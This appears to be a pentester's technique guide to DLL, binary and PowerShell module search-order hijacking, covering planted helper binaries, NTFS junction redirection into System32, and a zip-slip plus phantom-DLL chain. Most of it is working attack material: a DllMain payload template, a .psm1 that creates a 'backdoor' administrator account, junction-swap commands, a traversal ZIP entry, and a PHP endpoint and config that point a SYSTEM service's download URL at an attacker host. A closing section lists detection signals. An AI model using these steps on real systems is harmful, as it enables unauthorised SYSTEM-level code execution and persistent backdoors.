# DLL and Binary Search Order Hijacking

Windows/Linux resolve DLLs, executables, and modules by searching dirs in defined order. When user-writable dirs appear early — before trusted system paths — attacker plants file w/ expected name → code exec in context of loading process.

Four variants:
- **Untrusted search path / binary planting**: Helper executable resolved from user-writable dirs (home, CWD) before system paths
- **PowerShell module search order hijacking**: Privileged scripts using unqualified `Import-Module` resolve relative paths before `%PSModulePath%`; SYSTEM loads planted `.psm1`
- **NTFS junction-based DLL planting**: Privileged service moves files from user-controllable dir w/o validating reparse points; junction swap redirects write into protected path
- **ZIP slip + DLL sideloading chain**: Service w/ user-writable config downloads + extracts ZIP w/o sanitizing filenames → path traversal writes missing DLL (`wow64log.dll`) into System32

## Indicators

1. User-writable dirs in binary/DLL search order (home dir, CWD, app data) appearing before `System32`/`/usr/bin`
2. Unqualified `Import-Module` calls in privileged scripts running from dir where Users can create subdirs
3. Privileged services operating on user-controllable paths (storage path from writable config/registry)
4. Phantom DLL targets — SYSTEM processes loading DLLs absent from system by default

```powershell
icacls C:\<Application>\Tasks\
icacls "C:\ProgramData\<Application>"
icacls C:\<Application>\Tasks\ | findstr /i "users everyone"
accesschk.exe -wdqs Users "C:\ProgramData"

schtasks /query /fo list /v | findstr /i "task\|run as\|action"

Get-ChildItem -Path C:\ -Recurse -Filter *.ps1 -ErrorAction SilentlyContinue |
    Select-String -Pattern "import-module\s+'[^\\:]+" |
    Select-Object Path, Line

# ProcMon: Result=NAME NOT FOUND, Path contains .dll, User=SYSTEM
```

```bash
# Linux: trace binary resolution order
strace -f -e trace=stat,execve -o /tmp/trace.log <application>
```

### Common Phantom DLL Targets

| DLL Name | Loading Service | Default Presence |
|---|---|---|
| `ualapi.dll` | Windows Print Spooler (`spoolsv.exe`) | Not present on Windows 10 by default |
| `wow64log.dll` | `netsh.exe` 32-bit subprocess | Absent by default |
| `wlanapi.dll` | Various services on systems without WiFi | Absent on some server configurations |
| `fxstiff.dll` / `fxstmp.dll` | Windows Fax Service | Absent when Fax not installed |
| `wlbsctrl.dll` | Various services | Absent in many configurations |

---

## Variant 1: Untrusted Search Path / Helper Binary Hijacking

Applications resolve helper binaries by iterating candidate dirs. When user-writable dirs appear before system paths, planted binary w/ expected name executes w/ victim's privileges.

```bash
# Linux strace — look for user-writable ENOENT before successful hit
stat("/home/osboxes/fzsftp", ...)       = -1 ENOENT
stat("/home/osboxes/bin/fzsftp", ...)   = -1 ENOENT
stat("/usr/bin/fzsftp", ...)            = 0  (found)
```

```bash
# Plant benign PoC first
cat > ~/expected_binary_name << 'EOF'
#!/bin/bash
touch /tmp/hijack_proof
exec /usr/bin/real_binary_name "$@"
EOF
chmod +x ~/expected_binary_name
```

```c
// Windows DLL hijack
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        WinExec("cmd.exe /c <payload>", SW_HIDE);
    }
    return TRUE;
}
```

---

## Variant 2: PowerShell Module Search Order Hijacking

PowerShell resolution order for `Import-Module '<Name>'` (no full path):
1. `.\WindowsPowerShell\Modules\<Name>\<Name>.psm1` (relative to script working dir)
2. `$HOME\Documents\WindowsPowerShell\Modules\`
3. `C:\Windows\System32\WindowsPowerShell\v1.0\Modules\`
4. `C:\Program Files\WindowsPowerShell\Modules\`

If SYSTEM-context scheduled task runs script from dir where `BUILTIN\Users` has `(CI)(AD)(WD)`, attacker creates relative module path + plants `.psm1`.

```cmd
schtasks /query /fo list /v | findstr /i "task\|run as\|action"
icacls C:\<Application>\Tasks\
icacls C:\<Application>\Tasks\ | findstr /i "users everyone"
```

| Condition | Check |
|---|---|
| Script runs as SYSTEM | `schtasks /query /fo list /v` |
| Script dir allows user-created subdirs | `icacls` — look for `(CI)(AD)(WD)` for Users |
| Script uses unqualified `Import-Module` | `Select-String -Pattern "import-module\s+'[^\\:]+"` |

```cmd
mkdir WindowsPowerShell\Modules\webAdministration\
echo New-Item C:\pwned.txt > WindowsPowerShell\Modules\webAdministration\webAdministration.psm1
```

Or add backdoor user:
```powershell
# webAdministration.psm1
net user backdoor P@ssw0rd123 /add
net localgroup Administrators backdoor /add
```

---

## Variant 3: NTFS Junction-Based DLL Planting via Privileged File Move

SYSTEM services performing file move/copy ops on user-controllable dirs w/o validating NTFS reparse points. Unprivileged user replaces subdir w/ junction → `C:\Windows\System32` → privileged service moves file through junction → attacker-controlled DLL written into System32.

```cmd
icacls "C:\ProgramData\<Application>"
accesschk.exe -wdqs Users "C:\ProgramData"
```

```cmd
REM Step 1: Configure app to use user-controlled dir (e.g. C:\test)
REM Step 2: Plant malicious DLL
mkdir C:\test\Downloads
copy malicious.dll C:\test\Downloads\ualapi.dll

REM Step 3: Replace dir with junction
rmdir C:\test\Downloads
mklink /J C:\test\Downloads C:\Windows\System32
```

```powershell
# PowerShell (no elevation required)
Remove-Item C:\test\Downloads -Force
New-Item -ItemType Junction -Path C:\test\Downloads -Target C:\Windows\System32
```

```cmd
REM Step 5: Trigger DLL load (Print Spooler target)
net stop spooler && net start spooler
```

---

## Variant 4: ZIP Slip + DLL Sideloading Chain

Four weaknesses chained:
1. User-writable JSON config controls download URLs for SYSTEM-level service
2. Service extracts ZIP w/o sanitizing filenames → zip slip (path traversal)
3. SYSTEM-invoked binary (`netsh.exe`) loads `C:\Windows\System32\wow64log.dll` — doesn't exist by default
4. Zip slip plants malicious DLL into System32; triggerable service command loads it w/o restart

```bash
# Check config file permissions
icacls "C:\ProgramData\<vendor>\<agent>\nsbranding.json"
# If writable by regular users → exploitable

# ProcMon: Process Name = netsh.exe, Result = NAME NOT FOUND
# Look for wow64log.dll in C:\Windows\System32\
```

```bash
# Malicious ZIP with path traversal entry targeting System32
unzip -l payload.zip
# ../../../../Windows/Sysnative/wow64log.dll
```

```php
// getcertutil.php — serve malicious ZIP URL
if ($_GET['version'] === "")
    echo '{"version":"'.generateRandomString(rand(1,100)).'", "downloadurl":"https://ATTACKER/config/payload.zip"}';
```

```json
{
    "AddonManagerHost": "https://ATTACKER_SERVER"
}
```

Generalized: any service w/ (1) user-writable config controlling download URLs, (2) unsafe ZIP extraction as SYSTEM, (3) missing DLL in SYSTEM process, (4) triggerable service actions.

Tools: `procmon` (`NAME NOT FOUND` DLL loads), `slipit` (create traversal ZIPs: `pip3 install slipit`), `symboliclink-testing-tools` (`CreateMountPoint.exe`, `CreateSymlink.exe`).

---

## Key Takeaways

- Unifying principle: privileged process resolves file by searching sequence of locations; at least one location writable by low-priv user
- Windows DLL search order + PowerShell module resolution both exhibit this when apps use relative/unqualified names
- Linux: `execv()`/`execvp()` w/ user-controlled `PATH` or home-dir candidates before system paths = same exposure
- NTFS junctions creatable by unprivileged users from dirs they control; services without `FILE_FLAG_OPEN_REPARSE_POINT` follow transparently
- ZIP slip = delivery mechanism; phantom DLLs = payload vehicle; combine for reliable SYSTEM code exec
- Detection: unexpected `.psm1` creation in app dirs, junction creation adjacent to `%WINDIR%`, writes to System32 from non-SYSTEM non-TrustedInstaller, `NAME NOT FOUND` → `SUCCESS` for known phantom DLL paths
